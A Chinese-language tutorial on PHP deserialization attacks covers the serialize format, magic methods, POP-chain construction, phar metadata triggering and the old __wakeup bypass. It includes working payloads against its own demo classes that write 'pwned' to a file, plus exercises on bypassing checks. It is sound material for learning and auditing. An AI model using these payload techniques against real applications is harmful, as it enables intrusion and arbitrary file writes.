PHP 反序列化
========================================

本节导学
----------------------------------------
学完这一节，你能逐段读懂一条序列化字符串，能在源码里判断哪个入口真的可被外部触达，并能把三个普通类串成一条可用的 POP 链。
前置知识：PHP 面向对象基础（类、属性可见性、魔术方法），见 ``basic/code`` 与 ``language/php/index`` 的语法页面；HTTP 参数与编码见 ``network/http``。
真实工作中这项技能用在两处：审计时判断某个 ``unserialize`` 是否可被外部触达；应急时根据一段 ``O:`` 开头的字符串还原攻击者意图。

原理
----------------------------------------
``serialize()`` 把变量描述成一段自解释的字符串，``unserialize()`` 再照着这段描述把变量重建出来。关键在于：字符串里写明了"要实例化哪个类、给哪些属性赋什么值"，而这段字符串往往来自用户输入。

生活化的类比：这像把家具拆成零件装箱，箱子上贴着零件清单——类名、属性名、字节长度、值。反序列化就是照单组装。若清单由别人填写，他就能塞进一个"带电的零件"：组装过程中自动触发的构造、唤醒、析构动作，会替他执行危险操作。

因果链压成一句：字符串里的类名与属性值可控 → 重建对象时 PHP 必定调用魔术方法 → 魔术方法里的业务动作（写文件、发请求、拼 SQL）被执行 → 得到一条绕过正常业务入口的调用路径。

序列化格式逐段拆解
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
- ``b:1;``：布尔值，``b:1;`` 是 true，``b:0;`` 是 false
- ``i:42;``：整数，直接写值；``N;`` 表示 null，总共两个字符
- ``s:5:"hello";``：字符串，冒号后的数字是字节长度，必须与实际长度完全一致
- ``a:2:{...}``：数组，数字是元素个数，大括号里是成对的键与值
- ``O:5:"Cache":1:{...}``：对象，依次为类名字节长度、类名、属性个数、属性列表
- ``R:2;``：引用，指向第 2 个已出现的值；``r:2;`` 表示对象引用，跨对象时用后者

::

    # 生成一条最小序列化串
    php -r 'class C{public $a="x";public $b=1;} echo serialize(new C()), "\n";'

    # 输出，逐段读：O 表示对象 / 1 是类名长度 / "C" 是类名 / 2 是属性数
    O:1:"C":2:{s:1:"a";s:1:"x";s:1:"b";i:1;}

    # 应看到：属性名和字符串值都带 s: 长度前缀，整数不带长度

魔术方法触发时机
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
- ``__construct()``：``new`` 时触发；反序列化不调用它，所以它不能作为链的入口
- ``__destruct()``：对象被回收时触发；请求结束、变量被覆盖、``unset`` 都会提前触发，是 POP 链最常见的入口
- ``__wakeup()``：``unserialize()`` 建好对象后立刻触发，是进入业务逻辑最早的位置
- ``__sleep()``：``serialize()`` 时触发，属于写侧，利用价值低
- ``__toString()``：对象被当字符串使用（``echo``、拼接、比较）时触发
- ``__call()``：调用不存在的方法时触发；静态调用对应 ``__callStatic()``
- ``__get()`` 与 ``__set()``：读写不存在或不可见的属性时触发；``__isset()`` 与 ``__unset()`` 对应 ``isset`` 与 ``unset`` 操作
- ``__invoke()``：对象被当函数调用时触发

分类与判断
----------------------------------------
按入口位置分三类，各有判据。
- 显式调用：源码出现 ``unserialize($input)`` 或 ``unserialize(base64_decode($input))``，判据是"外部字符串直接进 unserialize"
- phar 隐式触发：全文没有 unserialize，但有文件函数接收 ``phar://`` 路径，判据是"文件操作 + 可控路径 + 可控 phar 文件"
- 会话与缓存：``session.serialize_handler`` 为 php 时 session 文件内容本身是序列化串，判据是"session 内容可写 + 目标类可加载"

按链的形态分两类。
- 魔术方法直连 sink：``__destruct`` 里直接写着 ``file_put_contents``、``system``，单类即可利用
- 多类拼接：入口方法只调用某个属性对象的方法，需要串三到四个类，这才是通常说的"链"

前置知识速查
----------------------------------------
- 属性可见性在 payload 里的写法：private 属性名前缀为真实 NUL 字节加类名加 NUL，protected 为 NUL 加星号加 NUL，public 不加前缀
- 长度前缀按字节算：``s:5:"pwned"`` 正确，``s:4:"pwned"`` 会让整个反序列化失败并返回 false
- 魔术方法不看你写不写括号：对象被回收就会走 ``__destruct``
- 类必须已定义或可自动加载：类不存在时得到 ``__PHP_Incomplete_Class``，魔术方法一个都不会触发
- 传参注意 URL 编码：``+`` 在查询串里会被解成空格，序列化串里的加号必须写成 ``%2B``

环境准备
----------------------------------------
- 前四个实验用本地解释器即可：``php -v`` 确认版本，PHP 7.4 与 8.x 各跑一遍做对照
- 起一个可写目录的容器：``docker run --rm -p PORT:80 -v SOURCE_DIR:/var/www/html php:7.4-apache``
- 靶场：vulhub 的 php 反序列化环境，或把本页 demo 丢进任意 LAMP 目录
- 生成 phar 需要关闭只读限制：``php -d phar.readonly=0 gen.php``

第一步：确认魔术方法的触发顺序
----------------------------------------
先不利用，只观察。把下面代码存成 ``demo.php``，在 CLI 运行。

::

    <?php
    class Cache {
        public $handler;
        public function __construct() { echo "[construct]\n"; }
        public function __destruct() { echo "[destruct]\n"; $this->handler->flush(); }
    }
    class Logger {
        public $sink;
        public $payload = '';
        public function __wakeup() { echo "[wakeup]\n"; }
        public function flush() {
            echo "[flush] payload=" . $this->payload . "\n";
            $this->sink->write($this->payload);
        }
    }
    class FileSink {
        public $file = '/tmp/proof.txt';
        public function write($content) { file_put_contents($this->file, $content); }
    }

    $c = new Cache();
    $c->handler = new Logger();
    $c->handler->sink = new FileSink();
    $c->handler->payload = 'hello';
    $s = serialize($c);
    echo $s, "\n";
    $obj = unserialize($s);

应看到：先 ``[construct]``，接着整串序列化结果，再 ``[wakeup]``，脚本结束时 ``[destruct]`` 与 ``[flush]`` 连着出现，``/tmp/proof.txt`` 内容是 hello。判读要点：``[construct]`` 只出现一次，说明反序列化不会走构造函数，构造函数不能当链的入口。

第二步：手写 payload 并替换赋值
----------------------------------------
不看序列化器，自己拼字符串。目标是让 ``/tmp/proof.txt`` 变成 ``pwned``。

::

    # 结构：Cache 有 1 个属性 handler → Logger 有 2 个属性 → FileSink 有 1 个属性
    ?data=O:5:"Cache":1:{s:7:"handler";O:6:"Logger":2:{s:4:"sink";O:8:"FileSink":1:{s:4:"file";s:14:"/tmp/proof.txt";}s:7:"payload";s:5:"pwned";}}

    # 对应的服务端入口
    <?php $o = unserialize($_GET['data']);

应看到：请求结束后 ``cat /tmp/proof.txt`` 输出 pwned，响应体没有警告。若返回空页面且文件没变化，先把这段 payload 丢给本地 ``var_dump(unserialize($s))``，看是 false 还是对象。

第三步：POP 链的构造方法
----------------------------------------
从入口往 sink 倒推，四步。
1. 找入口：全局搜索 ``__destruct``、``__wakeup``、``__toString``、``__call``，圈出反序列化时一定会被调用的方法
2. 找跳板：入口方法里每一处对 ``$this->xxx`` 的方法调用都是可替换的跳板，因为属性值在 payload 里完全可控
3. 找 sink：在项目里搜 ``file_put_contents``、``system``、``call_user_func``、``eval`` 与 SQL 拼接，看哪个方法能碰到
4. 串链：让入口类的属性指向中转类实例，中转类的属性再指向 sink 实例，每一跳的方法名必须真实存在

链是否成立只看三件事：方法存在、参数能传进去、对象构造不依赖运行时的额外状态。

第四步：phar 触发的条件
----------------------------------------
phar 把序列化后的 metadata 塞进一个"合法文件"，业务只要用文件函数读它，metadata 就会被反序列化。

::

    <?php
    // gen.php，需 php -d phar.readonly=0 运行
    $p = new Phar('/tmp/exp.phar');
    $p->startBuffering();
    $p->addFromString('a.txt', 'x');
    $p->setStub("<?php __HALT_COMPILER(); ?>");
    $p->setMetadata(new Logger());
    $p->stopBuffering();

    // 触发点：任何接收 phar:// 路径的文件函数
    file_exists('phar:///tmp/exp.phar/a.txt');

成立条件三条：能上传后缀随意的文件且内容含 ``__HALT_COMPILER();``、业务里有文件函数接收路径、路径能被拼成 ``phar://`` 形式。应看到：``file_exists`` 执行时 Logger 的 ``__wakeup`` 被触发，文件本身不必是可执行 PHP。

第五步：验证版本差异导致的绕过
----------------------------------------
在 PHP 5.6.25 与 7.0.10 之前的版本，payload 声明的属性个数大于实际个数时 ``__wakeup`` 会被跳过，可用来绕开唤醒里的校验。

::

    # 正常写法是 2 个属性，这里声明 3 个，只给 2 个
    O:6:"Logger":3:{s:4:"sink";O:8:"FileSink":1:{s:4:"file";s:14:"/tmp/proof.txt";}s:7:"payload";s:5:"pwned";}

判读方式：给 ``__wakeup`` 加一段白名单判断，若 payload 仍然生效，说明目标落在受影响区间；修复版本会抛错或正常执行唤醒。

验证与判读
----------------------------------------
- 成功的硬证据是副作用：文件内容、外连记录、命令输出，而不是"页面看起来正常"
- 返回 ``bool(false)``：格式错，先算长度前缀，再查 NUL 字节是否被转义
- 返回对象但没有任何动作：魔术方法未触发或走不到 sink；返回 ``__PHP_Incomplete_Class`` 则说明目标没有这个类，换一个已加载的类做入口
- 失败时先查三件事：payload 是否能被本地还原、类是否可达、入口方法是否真的被执行（插一行日志最快）

常见坑
----------------------------------------
- 现象：本地能打，目标没反应。原因：目标未自动加载该类，得到的对象是残留类。
- 现象：一定失败。原因：长度按字符数写而不是字节数，含中文的值必然差几位。
- 现象：private 属性赋不进去。原因：前缀写成了字面量 %00，而不是真实的 NUL 字节。
- 现象：引用错乱或值串位。原因：``R:`` 的下标是"第几个值"而不是"第几个属性"，数错就指到别的元素。
- 现象：phar 生成报错。原因：``phar.readonly`` 未关闭，或后缀被限制，改用无后缀文件名。
- 现象：唤醒绕过不成立。原因：目标版本已修复，该技巧只影响 5.6.25 与 7.0.10 之前。

练习
----------------------------------------
1. 打印一个同时含数组、对象、引用的结构，逐段标注每个数字的含义
2. 把第二步的 payload 改成 protected 属性版本，说明前缀该怎么写
3. 给 ``__wakeup`` 加白名单校验，再构造一份能绕过它的 payload
4. 用 phar 实现同样效果，要求全程不出现 ``unserialize`` 调用
5. 组合题：目标只允许上传图片并对上传文件调用 ``getimagesize``，设计一条仍能触发反序列化的路径

小结
----------------------------------------
原理：序列化串自带类名与属性值，反序列化按它重建对象并触发魔术方法。
判据：外部字符串进 unserialize、文件函数吃 phar 路径、session 内容可写，三者有一个就继续挖。
动作：从 ``__destruct`` 与 ``__wakeup`` 找入口，顺属性接到 sink，手写 payload 用副作用验证。

参考链接
----------------------------------------
- `PHP: Magic Methods <https://www.php.net/manual/en/language.oop5.magic.php>`_
- `PHP: serialize <https://www.php.net/manual/en/function.serialize.php>`_
- `PHP: Phar 与对象元数据 <https://www.php.net/manual/en/phar.using.object.php>`_
- `OWASP Deserialization Cheat Sheet <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html>`_
